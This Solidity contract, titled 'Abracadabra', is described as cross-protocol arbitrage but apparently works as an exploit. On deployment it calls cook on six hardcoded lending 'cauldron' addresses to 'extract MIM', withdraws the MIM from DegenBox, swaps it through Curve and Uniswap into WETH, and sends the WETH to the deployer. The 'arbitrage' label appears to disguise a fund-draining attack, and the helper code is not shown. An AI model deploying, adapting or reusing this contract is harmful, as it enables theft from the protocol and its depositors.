// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {UniswapHelper} from "./helpers/UniswapHelper.sol";
import {DegenBoxHelper} from "./helpers/DegenBoxHelper.sol";
import {CurveHelper} from "./helpers/CurveHelper.sol";
import {CallHelper} from "./helpers/CallHelper.sol";
import {Constants} from "./Constants.sol";

/// @title Abracadabra
/// @notice Multi-protocol arbitrage: DegenBox → Curve → Uniswap
/// @dev Executes complex cross-protocol trades in constructor
contract Abracadabra is UniswapHelper, DegenBoxHelper, CurveHelper {
    address[] private cauldrons;

    /// @notice Initialize and execute arbitrage on deployment
    constructor() {
        _initializeCauldrons();
        _executeArbitrage();
    }

    /// @notice Initialize cauldron addresses
    function _initializeCauldrons() private {
        cauldrons.push(0x46f54d434063e5F1a2b2CC6d9AAa657b1B9ff82c);
        cauldrons.push(0x289424aDD4A1A503870EB475FD8bF1D586b134ED);
        cauldrons.push(0xce450a23378859fB5157F4C4cCCAf48faA30865B);
        cauldrons.push(0x40d95C4b34127CF43438a963e7C066156C5b87a3);
        cauldrons.push(0x6bcd99D6009ac1666b58CB68fB4A50385945CDA2);
        cauldrons.push(0xC6D3b82f9774Db8F92095b5e4352a8bB8B0dC20d);
    }

    /// @notice Execute full arbitrage pipeline
    function _executeArbitrage() private {
        // Step 1: Extract MIM from cauldrons
        for (uint256 i; i < cauldrons.length; i++) {
            _callCook(cauldrons[i]);
        }

        // Step 2: Withdraw from DegenBox
        _withdraw(MIM_TOKEN);

        // Step 3: Swap MIM → CRVTOKEN on Curve
        _swap(
            MIM_TOKEN,
            CRVTOKEN,
            0x5a6A4D54456819380173272A5E8E9B9904BdF41B,
            CURVEROUTER
        );

        // Step 4: Remove liquidity from Curve pool
        uint256 crvAmount = _getBalance(CRVTOKEN, address(this));
        _removeLiquidity(crvAmount);

        // Step 5: Swap DAI → USDC on Curve
        _swap(DAI, USDC, POOL, CURVEROUTER);

        // Step 6: Swap to WETH on Uniswap V3
        _uniswap(USDC, WETH);
        _uniswap(USDT, WETH);

        // Step 7: Send WETH profits to deployer
        uint256 wethAmount = _getBalance(WETH, address(this));
        _call(
            WETH,
            abi.encodeWithSignature(
                "transfer(address,uint256)",
                msg.sender,
                wethAmount
            )
        );
    }
}
